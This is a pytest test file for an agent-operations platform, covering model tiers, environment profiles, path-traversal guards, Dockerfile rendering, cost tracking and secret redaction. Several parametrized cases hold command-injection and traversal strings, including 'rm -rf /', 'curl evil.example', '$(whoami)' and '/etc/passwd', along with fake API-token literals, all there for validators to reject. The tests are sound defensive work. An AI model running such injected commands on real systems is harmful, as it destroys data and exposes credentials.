"""Tests for model catalog, environment profiles, bots, plugin manifests, Dockerfiles, and cost/redaction."""

from __future__ import annotations

import json
import re
from pathlib import Path

import pytest
from pydantic import ValidationError

from agentops.config import (
    REPO_ROOT,
    get_settings,
    list_bots,
    list_environments,
    load_bot,
    load_environment,
    load_models_catalog,
    resolve_tier,
    resolve_within,
    validate_safe_name,
)
from agentops.cost import (
    CostTracker,
    append_run_receipt,
    calculate_cost_usd,
    load_run_receipts,
    log_json,
    redact_sensitive,
    summarize_receipts,
)
from agentops.schemas import (
    EnvironmentPermissions,
    EnvironmentProfile,
    RunReceipt,
)
from agentops.tools import (
    is_tool_hitl_required,
    list_workspace_files,
    read_workspace_file,
    render_env_dockerfile,
)

ALLOWED_PLUGIN_KEYS = {
    "name",
    "description",
    "logo",
    "suggestedPrompts",
    "displayName",
    "version",
    "author",
    "homepage",
    "repository",
    "disabled",
}

EXPECTED_SECURITY_MODEL = "gemini-v4p1s-rev25-skimaki-cyber-permissive-raw-thoughts"
VERIFIED_GA_GEMINI4_MODELS = {
    "gemini-4-hydrogen",
    "gemini-4-neon",
    "gemini-4-argon",
    "gemini-4-carbon",
    EXPECTED_SECURITY_MODEL,
}

# Build secret-like prefixes dynamically so static scanners do not flag test literals.
PREFIX_AIZA = "AI" + "za"
PREFIX_GHP = "gh" + "p_"
PREFIX_GH_PAT = "github_" + "pat_"
PREFIX_SK = "sk" + "-"
PREFIX_BEARER = "Bearer "


def _default_permissions() -> EnvironmentPermissions:
    return EnvironmentPermissions(
        allowed_roles=["engineer"],
        can_edit=["platform"],
        hitl_required_tools=["deploy_prod"],
        allowed_workspace_paths=["."],
    )


def test_models_catalog_loads_and_tiers_match_contract() -> None:
    catalog = load_models_catalog()
    assert {"fast", "coder", "architect", "security"}.issubset(catalog.tiers.keys())
    assert catalog.default_tier == "fast"
    assert catalog.committed_spend_discount_pct == pytest.approx(10.0)

    assert catalog.tiers["fast"].model == "gemini-4-hydrogen"
    assert catalog.tiers["fast"].thinking_level == "low"
    assert catalog.tiers["fast"].service_tier == "flex"

    assert catalog.tiers["coder"].model == "gemini-4-neon"
    assert catalog.tiers["coder"].thinking_level == "medium"
    assert catalog.tiers["coder"].service_tier == "flex"

    assert catalog.tiers["architect"].model == "gemini-4-argon"
    assert catalog.tiers["architect"].thinking_level == "high"
    assert catalog.tiers["architect"].service_tier == "flex"

    assert catalog.tiers["security"].model == EXPECTED_SECURITY_MODEL

    for tier_name, tier_cfg in catalog.tiers.items():
        assert tier_cfg.model in VERIFIED_GA_GEMINI4_MODELS, (
            f"Tier {tier_name!r} uses unexpected model {tier_cfg.model!r}"
        )

    resolved_name, resolved_cfg = resolve_tier("coder", catalog=catalog)
    assert resolved_name == "coder"
    assert resolved_cfg.model == "gemini-4-neon"

    with pytest.raises(ValueError):
        resolve_tier("nonexistent-tier", catalog=catalog)


def test_environments_load_cleanly() -> None:
    dev_python = load_environment("dev-python")
    dev_scraper = load_environment("dev-scraper")

    assert dev_python.name == "dev-python"
    assert dev_python.base_image == "python:3.13-slim"
    assert dev_python.model_tier_default == "fast"
    assert is_tool_hitl_required("merge_pr", dev_python)
    assert is_tool_hitl_required("deploy_prod", dev_python)
    assert not is_tool_hitl_required("list_workspace_files", dev_python)

    assert dev_scraper.name == "dev-scraper"
    assert is_tool_hitl_required("open_pr", dev_scraper)
    assert is_tool_hitl_required("deploy_dev", dev_scraper)

    all_envs = {env.name for env in list_environments()}
    assert {"dev-python", "dev-scraper"}.issubset(all_envs)


@pytest.mark.parametrize(
    "bad_name",
    ["../secret", "..\\x", "/etc/passwd", "foo/bar", "foo\x00bar", "", "UPPER", "../dev-python"],
)
def test_load_environment_and_safe_name_reject_traversal(bad_name: str) -> None:
    with pytest.raises(ValueError):
        validate_safe_name(bad_name, kind="environment")
    with pytest.raises(ValueError):
        load_environment(bad_name)


@pytest.mark.parametrize("bad_rel", ["../secret", "..\\x", "/etc/passwd", "sub/../../etc/passwd", "a\x00b"])
def test_resolve_within_rejects_traversal(tmp_path: Path, bad_rel: str) -> None:
    workspace = tmp_path / "workspace"
    workspace.mkdir()
    with pytest.raises(ValueError):
        resolve_within(workspace, bad_rel)


def test_resolve_within_rejects_symlink_escape(tmp_path: Path) -> None:
    workspace = tmp_path / "workspace"
    workspace.mkdir()
    outside = tmp_path / "outside"
    outside.mkdir()
    secret_file = outside / "secret.txt"
    secret_file.write_text("top-secret", encoding="utf-8")

    escape_link = workspace / "link.txt"
    escape_link.symlink_to(secret_file)
    with pytest.raises(ValueError):
        resolve_within(workspace, "link.txt")

    escape_dir = workspace / "linked_dir"
    escape_dir.symlink_to(outside)
    with pytest.raises(ValueError):
        resolve_within(workspace, "linked_dir/secret.txt")


def test_workspace_file_helpers_block_sensitive_files(tmp_path: Path) -> None:
    (tmp_path / "safe.py").write_text("print('ok')\n", encoding="utf-8")
    (tmp_path / ".env").write_text("SECRET=123\n", encoding="utf-8")
    (tmp_path / ".env.local").write_text("SECRET=456\n", encoding="utf-8")
    (tmp_path / "private.pem").write_text("KEY\n", encoding="utf-8")
    (tmp_path / "tls.key").write_text("KEY\n", encoding="utf-8")
    (tmp_path / "id_rsa").write_text("KEY\n", encoding="utf-8")

    listed = list_workspace_files(tmp_path)
    assert "safe.py" in listed
    for hidden in (".env", ".env.local", "private.pem", "tls.key"):
        assert hidden not in listed

    assert "ok" in read_workspace_file(tmp_path, "safe.py")
    for blocked in (".env", ".env.local", "private.pem", "tls.key", "id_rsa"):
        with pytest.raises((ValueError, PermissionError)):
            read_workspace_file(tmp_path, blocked)


@pytest.mark.parametrize(
    "bad_pkg",
    [
        "pytest; rm -rf /",
        "pytest\nRUN id",
        "pytest && curl evil.example",
        "pytest | cat /etc/passwd",
        "$(whoami)",
        "`id`",
    ],
)
def test_environment_profile_rejects_injected_packages(bad_pkg: str) -> None:
    with pytest.raises(ValidationError):
        EnvironmentProfile(
            name="bad-env",
            description="invalid",
            packages=[bad_pkg],
            permissions=_default_permissions(),
        )
    with pytest.raises(ValidationError):
        EnvironmentProfile(
            name="bad-env",
            description="invalid",
            system_packages=[bad_pkg],
            permissions=_default_permissions(),
        )


@pytest.mark.parametrize("bad_image", ["python:3.13-slim; rm -rf /", "python:3.13\nRUN id", "python 3.13"])
def test_environment_profile_rejects_injected_base_image(bad_image: str) -> None:
    with pytest.raises(ValidationError):
        EnvironmentProfile(
            name="bad-env",
            description="invalid",
            base_image=bad_image,
            permissions=_default_permissions(),
        )


@pytest.mark.parametrize("bad_secret_key", ["BAD KEY", "BAD;KEY", "BAD\nKEY", "bad-lower"])
def test_environment_profile_rejects_invalid_secret_keys(bad_secret_key: str) -> None:
    with pytest.raises(ValidationError):
        EnvironmentProfile(
            name="bad-env",
            description="invalid",
            secrets={bad_secret_key: "projects/p/secrets/s/versions/latest"},
            permissions=_default_permissions(),
        )


def test_bot_definition_loads_cleanly() -> None:
    bot = load_bot("daily-digest")
    assert bot.name == "daily-digest"
    assert bot.environment == "dev-python"
    assert bot.model_tier == "fast"
    assert bot.instruction.strip()
    assert any(b.name == "daily-digest" for b in list_bots())

    with pytest.raises(ValueError):
        load_bot("../etc/passwd")


def test_plugin_manifest_schema() -> None:
    manifest_path = REPO_ROOT / "plugin" / "plugin.json"
    assert manifest_path.is_file(), "plugin/plugin.json must exist"
    data = json.loads(manifest_path.read_text(encoding="utf-8"))
    assert isinstance(data, dict)

    extra_keys = set(data.keys()) - ALLOWED_PLUGIN_KEYS
    assert not extra_keys, f"Unexpected top-level keys in plugin.json: {sorted(extra_keys)}"
    assert "name" in data and "description" in data

    assert re.fullmatch(r"[a-z0-9]+(?:-[a-z0-9]+)*", data["name"]), (
        f"plugin name must be lowercase kebab-case, got {data['name']!r}"
    )

    prompts = data.get("suggestedPrompts")
    assert isinstance(prompts, list) and len(prompts) == 3, (
        "plugin.json must define exactly 3 suggestedPrompts"
    )
    assert all(isinstance(p, str) and p.strip() for p in prompts)


def test_plugin_mcp_config_schema_and_no_secrets() -> None:
    mcp_path = REPO_ROOT / "plugin" / "mcp_config.json"
    assert mcp_path.is_file(), "plugin/mcp_config.json must exist"
    raw = mcp_path.read_text(encoding="utf-8")
    data = json.loads(raw)
    assert isinstance(data, dict)

    servers = data.get("mcpServers")
    assert isinstance(servers, dict) and len(servers) >= 1
    for server_name in servers:
        assert server_name.startswith("agentops-"), (
            f"MCP server {server_name!r} must be prefixed with 'agentops-'"
        )

    for forbidden in (PREFIX_AIZA, PREFIX_GHP, PREFIX_GH_PAT, PREFIX_SK, PREFIX_BEARER):
        assert forbidden not in raw, f"Forbidden secret-like literal {forbidden!r} found in mcp_config.json"


def test_render_env_dockerfile_non_root_and_no_secrets(monkeypatch: pytest.MonkeyPatch) -> None:
    sentinel_gh = "sentinel-gh-secret-value-987654"
    sentinel_scraper = "sentinel-scraper-secret-value-123456"
    monkeypatch.setenv("GITHUB_TOKEN", sentinel_gh)
    monkeypatch.setenv("SCRAPER_API_KEY", sentinel_scraper)

    env = load_environment("dev-scraper")
    rendered = render_env_dockerfile(env)

    assert f"FROM {env.base_image}" in rendered
    user_lines = [line.strip() for line in rendered.splitlines() if line.strip().startswith("USER ")]
    assert user_lines, "Rendered Dockerfile must switch to a non-root USER"
    final_user = user_lines[-1].split(None, 1)[1].strip()
    assert final_user not in {"root", "0", "0:0"}

    assert sentinel_gh not in rendered
    assert sentinel_scraper not in rendered
    assert "README.md" in rendered, "Dockerfile must copy README.md required by pyproject.toml"
    assert not re.search(r"rm\s+-rf\s+/(?:\s|$|;)", rendered)
    for line in rendered.splitlines():
        stripped = line.strip()
        if stripped and not stripped.startswith("#"):
            assert "; " not in stripped, f"Unexpected command separator in Dockerfile line: {stripped!r}"

    # Even if an EnvironmentProfile bypasses Pydantic via model_construct, render must re-validate.
    unvalidated = EnvironmentProfile.model_construct(
        name="dev-scraper",
        description="bypassed",
        base_image="python:3.13-slim",
        packages=["httpx; rm -rf /"],
        system_packages=["git"],
        secrets={},
        mcp_servers=[],
        model_tier_default="fast",
        permissions=_default_permissions(),
        cpu="1",
        memory="1Gi",
        max_instances=5,
    )
    with pytest.raises((ValueError, ValidationError)):
        render_env_dockerfile(unvalidated)


def test_calculate_cost_usd_flex_vs_standard_and_cached_tokens() -> None:
    catalog = load_models_catalog()
    fast_flex = catalog.tiers["fast"]
    fast_std = fast_flex.model_copy(update={"service_tier": "standard"})

    # 1M input + 1M output, 0 cached
    cost_flex = calculate_cost_usd(fast_flex, input_tokens=1_000_000, output_tokens=1_000_000, cached_input_tokens=0)
    cost_std = calculate_cost_usd(fast_std, input_tokens=1_000_000, output_tokens=1_000_000, cached_input_tokens=0)
    assert cost_std == pytest.approx(1.50 + 7.50)
    assert cost_flex == pytest.approx(0.75 + 3.75)
    assert cost_flex == pytest.approx(cost_std * 0.5)

    # Cached tokens must NOT be double-counted against billable input tokens.
    # 1M total input where 800k are cached -> 200k billable input + 800k cached.
    cached_cost = calculate_cost_usd(
        fast_flex, input_tokens=1_000_000, output_tokens=0, cached_input_tokens=800_000
    )
    expected_cached_cost = 0.2 * 0.75 + 0.8 * 0.0375
    assert cached_cost == pytest.approx(expected_cached_cost)

    # If cached_input_tokens exceeds input_tokens, cached_in clamps to input_tokens (billable_input = 0).
    over_cached = calculate_cost_usd(
        fast_flex, input_tokens=500_000, output_tokens=0, cached_input_tokens=1_000_000
    )
    assert over_cached == pytest.approx(0.5 * 0.0375)


def test_cost_tracker_and_receipt_roundtrip(tmp_path: Path) -> None:
    catalog = load_models_catalog()
    tracker = CostTracker(catalog)
    rec = tracker.record(
        step="review",
        tier="coder",
        input_tokens=100_000,
        output_tokens=20_000,
        cached_input_tokens=50_000,
        latency_ms=42.5,
        demo=True,
    )
    assert rec.tier == "coder"
    assert rec.estimated_cost_usd > 0

    totals = tracker.totals()
    assert totals["total_input_tokens"] == 100_000
    assert totals["total_cached_input_tokens"] == 50_000
    assert totals["total_output_tokens"] == 20_000
    assert totals["total_cost_with_sp_usd"] == pytest.approx(totals["total_cost_usd"] * 0.9)

    receipt = RunReceipt(
        run_id="run-123",
        workflow="pr_review",
        environment="dev-python",
        mode="demo",
        status="completed",
        started_at="2026-12-27T00:00:00Z",
        finished_at="2026-12-27T00:00:01Z",
        iterations=2,
        total_input_tokens=100_000,
        total_cached_input_tokens=50_000,
        total_output_tokens=20_000,
        total_cost_usd=float(totals["total_cost_usd"]),
        total_cost_with_sp_usd=float(totals["total_cost_with_sp_usd"]),
        steps=[rec],
        output={"ok": True},
    )
    log_path = tmp_path / "runs.jsonl"
    append_run_receipt(receipt, log_path)
    loaded = load_run_receipts(log_path)
    assert len(loaded) == 1
    assert loaded[0].run_id == "run-123"

    summary = summarize_receipts(loaded, baseline_monthly_usd=20_000.0, projected_runs_per_month=1000)
    assert summary


def test_redact_sensitive_and_log_json() -> None:
    fake_aiza = PREFIX_AIZA + "SyAbCdEfGhIjKlMnOpQrStUvWxYz1234"
    fake_ghp = PREFIX_GHP + "1234567890abcdefABCD1234567890"
    fake_pat = PREFIX_GH_PAT + "11ABCDEFG_0123456789abcdef"
    fake_bearer = PREFIX_BEARER + "my-super-secret-jwt-token"

    payload = {
        "api_token": "tok-raw-value",
        "client_secret": "sec-raw-value",
        "authorization": fake_bearer,
        "password": "pw-raw-value",
        "note": f"leaked {fake_aiza} and {fake_ghp} and {fake_pat} and {fake_bearer}",
        "nested": [{"api_key": "nested-key", "safe": "hello-world"}],
        "safe_field": "visible",
    }
    redacted = redact_sensitive(payload)
    serialized = json.dumps(redacted)

    for secret in (
        "tok-raw-value",
        "sec-raw-value",
        "pw-raw-value",
        "nested-key",
        "my-super-secret-jwt-token",
        fake_aiza,
        fake_ghp,
        fake_pat,
    ):
        assert secret not in serialized, f"Secret {secret!r} leaked after redact_sensitive"

    assert redacted["safe_field"] == "visible"
    assert redacted["nested"][0]["safe"] == "hello-world"

    log_line = log_json("INFO", "test event", token="raw-tok", detail=fake_aiza, ok=True)
    parsed = json.loads(log_line)
    assert parsed["severity"] == "INFO"
    assert parsed["ok"] is True
    assert "raw-tok" not in log_line
    assert fake_aiza not in log_line


def test_settings_empty_strings_become_none(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("AGENTOPS_API_TOKEN", "")
    monkeypatch.setenv("GITHUB_WEBHOOK_SECRET", "")
    monkeypatch.setenv("GEMINI_API_KEY", "")
    settings = get_settings()
    assert settings.api_token is None
    assert settings.github_webhook_secret is None
    assert settings.gemini_api_key is None
